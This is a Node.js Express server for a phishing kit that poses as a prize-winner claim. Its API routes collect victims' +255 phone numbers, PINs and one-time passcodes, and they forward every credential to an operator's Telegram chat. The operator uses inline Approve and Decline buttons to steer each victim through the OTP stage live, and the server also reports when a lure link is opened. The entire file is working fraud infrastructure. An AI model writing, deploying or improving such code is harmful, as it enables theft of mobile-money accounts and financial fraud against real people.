require('dotenv').config();
const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

/* ══════════════════════════════════════════════════════════
   ENV CONFIG — .trim() kills any invisible whitespace/newline
   ══════════════════════════════════════════════════════════ */
const BOT_TOKEN  = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT = (process.env.TELEGRAM_CHAT_ID   || '').trim();
const PORT       = process.env.PORT || 5000;

const sessions = new Map();

/* ══════════════════════════════════════════════════════════
   TELEGRAM BOT — polling OFF (webhook mode)
   ══════════════════════════════════════════════════════════ */
let bot = null;
if (BOT_TOKEN) {
  bot = new TelegramBot(BOT_TOKEN, { polling: false });
  console.log('🤖 Telegram bot initialized (webhook mode)');
} else {
  console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
}

/* ══════════════════════════════════════════════════════════
   HELPERS
   ══════════════════════════════════════════════════════════ */
function uid() {
  return Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}

async function sendToAdmin(text, inlineKeyboard) {
  if (!bot || !ADMIN_CHAT) return null;
  try {
    return await bot.sendMessage(ADMIN_CHAT, text, {
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: inlineKeyboard || [] }
    });
  } catch (e) {
    console.error('Telegram send error:', e.message);
    return null;
  }
}

/* ══════════════════════════════════════════════════════════
   WEBHOOK ROUTE
   • matches ANY token in the path (:token) so whitespace can never 404
   • acks Telegram FIRST (before processing) so the spinner always stops
   • logs every incoming update so you can prove callback_query arrives
   ══════════════════════════════════════════════════════════ */
app.post('/telegram/webhook/:token', (req, res) => {
  res.sendStatus(200);                    // ack Telegram immediately
  if (!bot) return;
  try {
    const u = req.body || {};
    if (u.callback_query) {
      console.log('📥 callback_query:', u.callback_query.data);
    } else if (u.message) {
      console.log('📥 message:', (u.message.text || '').slice(0, 40));
    } else {
      console.log('📥 update keys:', Object.keys(u).join(','));
    }
    bot.processUpdate(u);
  } catch (e) {
    console.error('processUpdate error:', e.message);
  }
});

/* ══════════════════════════════════════════════════════════
   STATIC FILES + PAGE ROUTES
   ══════════════════════════════════════════════════════════ */
app.use(express.static(__dirname));
app.get('/',        (_req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/otp',     (_req, res) => res.sendFile(path.join(__dirname, 'otp.html')));
app.get('/success', (_req, res) => res.sendFile(path.join(__dirname, 'success.html')));

/* ══════════════════════════════════════════════════════════
   HEALTHCHECK
   ══════════════════════════════════════════════════════════ */
app.get('/health', (_req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    sessions: sessions.size,
    bot: !!bot,
    adminConfigured: !!ADMIN_CHAT,
    mode: 'webhook',
    tokenTail: BOT_TOKEN ? BOT_TOKEN.slice(-6) : null,
    timestamp: new Date().toISOString()
  });
});

/* ══════════════════════════════════════════════════════════
   API — STEP 1
   ══════════════════════════════════════════════════════════ */
app.post('/api/winner-entry', async (req, res) => {
  const { phone, pin, lang, adminId } = req.body || {};
  if (!phone || !pin) return res.status(400).json({ ok: false, error: 'missing_fields' });

  const sessionId = uid();
  sessions.set(sessionId, {
    phone, pin, lang: lang || 'sw', adminId: adminId || null,
    status: 'pending', stage: 'pin', otp: null, createdAt: Date.now()
  });

  await sendToAdmin(
    `🏆 <b>New Winner Entry</b>\n\n` +
    `📱 Phone: <code>+255${phone}</code>\n` +
    `🔑 PIN: <code>${pin}</code>\n` +
    `🌐 Lang: ${lang || 'sw'}\n` +
    `🆔 Admin: ${adminId || '—'}\n` +
    `🧾 Session: <code>${sessionId}</code>`,
    [[
      { text: '✅ Approve', callback_data: `approve:${sessionId}` },
      { text: '❌ Decline', callback_data: `decline:${sessionId}` }
    ]]
  );
  res.json({ ok: true, sessionId });
});

/* ══════════════════════════════════════════════════════════
   POLL STATUS
   ══════════════════════════════════════════════════════════ */
app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ ok: false, error: 'not_found' });
  res.json({ ok: true, status: s.status, stage: s.stage });
});

/* ══════════════════════════════════════════════════════════
   API — STEP 2 OTP
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-entry', async (req, res) => {
  const { sessionId, otp } = req.body || {};
  const s = sessions.get(sessionId);
  if (!s) return res.status(404).json({ ok: false, error: 'session_not_found' });
  if (s.status !== 'otp_sent') return res.status(400).json({ ok: false, error: 'invalid_stage' });

  s.otp = otp; s.status = 'otp_pending'; s.stage = 'otp';

  await sendToAdmin(
    `🔐 <b>OTP Submitted</b>\n\n` +
    `📱 Phone: <code>+255${s.phone}</code>\n` +
    `🔑 PIN: <code>${s.pin}</code>\n` +
    `📩 OTP: <code>${otp}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>`,
    [[
      { text: '✅ Approve OTP', callback_data: `otp_approve:${sessionId}` },
      { text: '❌ Decline OTP', callback_data: `otp_decline:${sessionId}` }
    ]]
  );
  res.json({ ok: true });
});

/* ══════════════════════════════════════════════════════════
   RESEND OTP
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-resend', async (req, res) => {
  const { sessionId } = req.body || {};
  const s = sessions.get(sessionId);
  if (!s) return res.status(404).json({ ok: false, error: 'session_not_found' });

  await sendToAdmin(
    `🔄 <b>Resend OTP Requested</b>\n\n` +
    `📱 Phone: <code>+255${s.phone}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>`,
    []
  );
  res.json({ ok: true, message: 'code_expired' });
});

/* ══════════════════════════════════════════════════════════
   CALLBACK HANDLER
   ══════════════════════════════════════════════════════════ */
if (bot) {
  bot.on('callback_query', async (q) => {
    const [action, sessionId] = (q.data || '').split(':');
    const s = sessions.get(sessionId);

    console.log(`🔘 callback: action=${action} session=${sessionId} found=${!!s}`);

    const answer = (msg, alert = false) =>
      bot.answerCallbackQuery(q.id, { text: msg, show_alert: alert }).catch(e =>
        console.error('answerCallbackQuery error:', e.message)
      );

    const editKb = (label) =>
      bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: label, callback_data: 'noop' }]] },
        { chat_id: q.message.chat.id, message_id: q.message.message_id }
      ).catch(() => {});

    if (action === 'noop') return answer('');
    if (!s) return answer('Session expired', true);

    if (action === 'approve') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'otp_sent'; s.stage = 'otp';
      editKb('✅ Approved — waiting for OTP');
      return answer('Approved');
    }
    if (action === 'decline') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'declined'; s.stage = 'pin';
      editKb('❌ Declined');
      return answer('Declined');
    }
    if (action === 'otp_approve') {
      if (s.status !== 'otp_pending') return answer('Already handled');
      s.status = 'success'; s.stage = 'done';
      editKb('✅ OTP Approved — success');
      return answer('OTP Approved');
    }
    if (action === 'otp_decline') {
      if (s.status !== 'otp_pending') return answer('Already handled');
      s.status = 'failed'; s.stage = 'otp';
      editKb('❌ OTP Declined');
      return answer('OTP Declined');
    }
    return answer('');
  });
}

/* ══════════════════════════════════════════════════════════
   ADMIN LINK-OPEN
   ══════════════════════════════════════════════════════════ */
app.post('/api/notify-admin-link-opened', async (req, res) => {
  const { adminId, userAgent } = req.body || {};
  await sendToAdmin(
    `👁️ <b>Link Opened</b>\n\n` +
    `🆔 Admin: ${adminId || '—'}\n` +
    `🖥️ ${(userAgent || '').slice(0, 120)}`,
    []
  );
  res.json({ ok: true });
});

/* ══════════════════════════════════════════════════════════
   404
   ══════════════════════════════════════════════════════════ */
app.use((req, res) => {
  if (req.path.startsWith('/api/')) return res.status(404).json({ ok: false, error: 'not_found' });
  res.sendFile(path.join(__dirname, 'index.html'));
});

/* ══════════════════════════════════════════════════════════
   CLEANUP
   ══════════════════════════════════════════════════════════ */
setInterval(() => {
  const cutoff = Date.now() - 30 * 60 * 1000;
  for (const [id, s] of sessions) if (s.createdAt < cutoff) sessions.delete(id);
}, 5 * 60 * 1000);

/* ══════════════════════════════════════════════════════════
   START
   ══════════════════════════════════════════════════════════ */
app.listen(PORT, () => {
  console.log(`🚀 Server listening on port ${PORT}`);
  console.log(`   Mode:    webhook`);
  console.log(`   Route:   /telegram/webhook/:token  (matches anything)`);
  console.log(`   Bot:     ${bot ? 'enabled' : 'disabled'}`);
  console.log(`   Admin:   ${ADMIN_CHAT || '(not set)'}`);
  console.log(`   Token:   ...${BOT_TOKEN.slice(-6)}`);
});
